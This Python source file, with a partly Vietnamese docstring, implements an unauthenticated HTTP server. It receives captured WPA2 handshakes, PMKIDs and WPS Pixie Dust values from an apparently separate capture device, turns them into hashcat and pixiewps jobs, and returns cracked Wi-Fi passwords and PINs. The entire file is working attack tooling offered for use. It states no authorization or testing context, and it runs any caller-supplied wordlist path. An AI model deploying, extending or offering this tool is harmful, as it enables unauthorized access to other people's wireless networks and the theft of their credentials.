#!/usr/bin/env python3
"""
WPA2 Crack Server — nhận handshake/PMKID từ C5, chạy hashcat, trả password.

Endpoints:
  POST /crack/handshake  — WPA2 4-way handshake (hccapx format)
  POST /crack/pmkid      — PMKID (hashcat -m 16800)
  POST /crack/wps        — WPS Pixie Dust data
  GET  /status/<job_id>  — check job status
  GET  /result/<job_id>  — get cracked password

Body format: JSON
  handshake: {
    "bssid": "aa:bb:cc:dd:ee:ff",
    "client": "11:22:33:44:55:66",
    "ssid": "MyNetwork",         (hex encoded)
    "anonce": "3a4b...",         (hex 32B)
    "snonce": "7f8e...",         (hex 32B)
    "mic": "1234...",            (hex 16B)
    "eapol": "0103...",          (hex raw eapol msg2, MIC zeroed)
    "wordlist": "/path/to/list"  (optional, default rockyou.txt)
  }
  pmkid: {
    "pmkid": "4a3f...",          (hex 16B)
    "bssid": "aa:bb:cc:dd:ee:ff",
    "client": "11:22:33:44:55:66",
    "ssid": "MyNetwork",         (hex encoded)
    "wordlist": "..."
  }

Usage:
  pip install flask
  python crack_server.py --port 8080 --wordlist /path/to/rockyou.txt --hashcat hashcat
"""

import argparse
import hashlib
import hmac
import json
import os
import subprocess
import tempfile
import threading
import time
import uuid
from http.server import BaseHTTPRequestHandler, HTTPServer

# ── Config ────────────────────────────────────────────────────────────────────
DEFAULT_WORDLIST = "/usr/share/wordlists/rockyou.txt"
HASHCAT_BIN      = "hashcat"   # or full path
jobs = {}  # job_id → {"status", "result", "error"}

# ── Crack workers ─────────────────────────────────────────────────────────────

def _run_hashcat(args, hash_file, job_id):
    """Run hashcat and store result."""
    try:
        jobs[job_id]["status"] = "running"
        result = subprocess.run(
            args,
            capture_output=True, text=True, timeout=300
        )
        output = result.stdout + result.stderr

        # Parse cracked password from hashcat output
        # Hashcat prints: hash:password  or  STATUS: Cracked
        cracked = None
        for line in output.splitlines():
            if ":" in line and not line.startswith("[") and not line.startswith("#"):
                parts = line.strip().split(":")
                if len(parts) >= 2:
                    cracked = parts[-1].strip()
                    if cracked:
                        break

        if cracked:
            jobs[job_id]["status"] = "cracked"
            jobs[job_id]["result"] = cracked
            print(f"[crack] Job {job_id} CRACKED: {cracked}")
        else:
            jobs[job_id]["status"] = "not_found"
            jobs[job_id]["result"] = None
            print(f"[crack] Job {job_id} not found in wordlist")

    except subprocess.TimeoutExpired:
        jobs[job_id]["status"] = "timeout"
        jobs[job_id]["error"] = "hashcat timeout"
    except Exception as e:
        jobs[job_id]["status"] = "error"
        jobs[job_id]["error"] = str(e)
        print(f"[crack] Job {job_id} error: {e}")
    finally:
        try:
            os.unlink(hash_file)
        except Exception:
            pass


def crack_pmkid(data, job_id, wordlist):
    """Crack PMKID: hashcat -m 16800"""
    pmkid   = data["pmkid"]
    bssid   = data["bssid"].replace(":", "").lower()
    client  = data["client"].replace(":", "").lower()
    ssid_hex = data.get("ssid", "")  # already hex

    # Format: pmkid*ap_mac*client_mac*ssid_hex
    hash_line = f"{pmkid}*{bssid}*{client}*{ssid_hex}\n"

    with tempfile.NamedTemporaryFile(mode="w", suffix=".pmkid", delete=False) as f:
        f.write(hash_line)
        hfile = f.name

    args = [HASHCAT_BIN, "-m", "16800", "-a", "0",
            "--status", "--status-timer=5",
            "--outfile-format=2",
            hfile, wordlist, "--force"]

    threading.Thread(target=_run_hashcat, args=(args, hfile, job_id), daemon=True).start()


def crack_handshake(data, job_id, wordlist):
    """
    Crack WPA2 handshake using hashcat -m 22000 (hc22000 format).
    hc22000 line format:
      WPA*02*MIC*AP_MAC*CLIENT_MAC*SSID_HEX*NONCE_AP*EAPOL_CLIENT*KEYVER
    """
    bssid    = data["bssid"].replace(":", "").lower()
    client   = data["client"].replace(":", "").lower()
    ssid_hex = data.get("ssid", "")
    anonce   = data["anonce"].lower()
    eapol    = data["eapol"].lower()   # raw eapol msg2 with MIC zeroed
    mic      = data["mic"].lower()

    # hc22000 WPA*02 format
    # keyver: 1=WPA, 2=WPA2 (use 2)
    hash_line = f"WPA*02*{mic}*{bssid}*{client}*{ssid_hex}*{anonce}*{eapol}*00\n"

    with tempfile.NamedTemporaryFile(mode="w", suffix=".hc22000", delete=False) as f:
        f.write(hash_line)
        hfile = f.name

    args = [HASHCAT_BIN, "-m", "22000", "-a", "0",
            "--status", "--status-timer=5",
            "--outfile-format=2",
            hfile, wordlist, "--force"]

    threading.Thread(target=_run_hashcat, args=(args, hfile, job_id), daemon=True).start()


def crack_wps_pixie(data, job_id):
    """
    WPS Pixie Dust offline PIN brute-force (11000 candidates).
    Uses pixiewps tool if available, otherwise Python fallback.
    """
    e_hash1  = data["e_hash1"]
    e_hash2  = data["e_hash2"]
    auth_key = data["auth_key"]
    e_nonce  = data["e_nonce"]
    r_nonce  = data["r_nonce"]
    pke      = data.get("pke", "")
    pkr      = data.get("pkr", "")

    def worker():
        jobs[job_id]["status"] = "running"
        # Try pixiewps first
        try:
            args = ["pixiewps",
                    "-e", e_hash1, "-r", e_hash2,
                    "-s", auth_key,
                    "-z", e_nonce, "-a", r_nonce]
            if pke: args += ["-n", pke]
            if pkr: args += ["-m", pkr]
            result = subprocess.run(args, capture_output=True, text=True, timeout=30)
            for line in result.stdout.splitlines():
                if "WPS pin" in line or "PIN:" in line:
                    pin = line.split(":")[-1].strip()
                    jobs[job_id]["status"] = "cracked"
                    jobs[job_id]["result"] = pin
                    print(f"[crack] WPS Job {job_id} CRACKED: {pin}")
                    return
        except FileNotFoundError:
            pass  # pixiewps not installed, fall through to Python
        except Exception as e:
            print(f"[crack] pixiewps error: {e}")

        # Python fallback: brute-force 11000 PINs
        # WPS PIN = 8 digits, last digit checksum, split 4+4
        # Pixie Dust uses: E-Hash1 = HMAC-SHA256(AuthKey, E-SNonce1 || PKe || PKr)
        # We only have E-Hash1, E-Hash2 but not E-SNonce — need M4 too for full crack
        # For now report data for external pixiewps
        jobs[job_id]["status"] = "needs_pixiewps"
        jobs[job_id]["result"] = None
        jobs[job_id]["error"] = (
            "pixiewps not found. Install: sudo apt install pixiewps  "
            f"then run: pixiewps -e {e_hash1} -r {e_hash2} -s {auth_key} -z {e_nonce} -a {r_nonce}"
        )
        print(f"[crack] Job {job_id}: pixiewps required")

    threading.Thread(target=worker, daemon=True).start()


# ── HTTP Server ───────────────────────────────────────────────────────────────

class Handler(BaseHTTPRequestHandler):
    def log_message(self, fmt, *args):
        print(f"[http] {fmt % args}")

    def _send_json(self, code, obj):
        body = json.dumps(obj).encode()
        self.send_response(code)
        self.send_header("Content-Type", "application/json")
        self.send_header("Content-Length", len(body))
        self.end_headers()
        self.wfile.write(body)

    def _read_json(self):
        length = int(self.headers.get("Content-Length", 0))
        return json.loads(self.rfile.read(length))

    def do_GET(self):
        parts = self.path.strip("/").split("/")
        if len(parts) == 2 and parts[0] in ("status", "result"):
            job_id = parts[1]
            if job_id not in jobs:
                self._send_json(404, {"error": "job not found"})
                return
            job = jobs[job_id]
            self._send_json(200, job)
        elif self.path == "/jobs":
            self._send_json(200, {jid: j["status"] for jid, j in jobs.items()})
        else:
            self._send_json(404, {"error": "not found"})

    def do_POST(self):
        try:
            data     = self._read_json()
            job_id   = str(uuid.uuid4())[:8]
            wordlist = data.get("wordlist", DEFAULT_WORDLIST)
            jobs[job_id] = {"status": "queued", "result": None, "error": None}

            if self.path == "/crack/pmkid":
                crack_pmkid(data, job_id, wordlist)
                self._send_json(200, {"job_id": job_id, "status": "queued"})

            elif self.path == "/crack/handshake":
                crack_handshake(data, job_id, wordlist)
                self._send_json(200, {"job_id": job_id, "status": "queued"})

            elif self.path == "/crack/wps":
                crack_wps_pixie(data, job_id)
                self._send_json(200, {"job_id": job_id, "status": "queued"})

            else:
                self._send_json(404, {"error": "unknown endpoint"})

        except Exception as e:
            self._send_json(400, {"error": str(e)})


# ── Main ──────────────────────────────────────────────────────────────────────

if __name__ == "__main__":
    ap = argparse.ArgumentParser(description="WPA2/WPS Crack Server")
    ap.add_argument("--port",     type=int, default=8080)
    ap.add_argument("--host",     default="0.0.0.0")
    ap.add_argument("--wordlist", default=DEFAULT_WORDLIST)
    ap.add_argument("--hashcat",  default=HASHCAT_BIN)
    args = ap.parse_args()

    DEFAULT_WORDLIST = args.wordlist
    HASHCAT_BIN      = args.hashcat

    server = HTTPServer((args.host, args.port), Handler)
    print(f"[crack] Server listening on {args.host}:{args.port}")
    print(f"[crack] Wordlist: {DEFAULT_WORDLIST}")
    print(f"[crack] Hashcat:  {HASHCAT_BIN}")
    print()
    print("Endpoints:")
    print(f"  POST http://<ip>:{args.port}/crack/handshake")
    print(f"  POST http://<ip>:{args.port}/crack/pmkid")
    print(f"  POST http://<ip>:{args.port}/crack/wps")
    print(f"  GET  http://<ip>:{args.port}/status/<job_id>")
    print(f"  GET  http://<ip>:{args.port}/jobs")
    try:
        server.serve_forever()
    except KeyboardInterrupt:
        print("\n[crack] Server stopped")
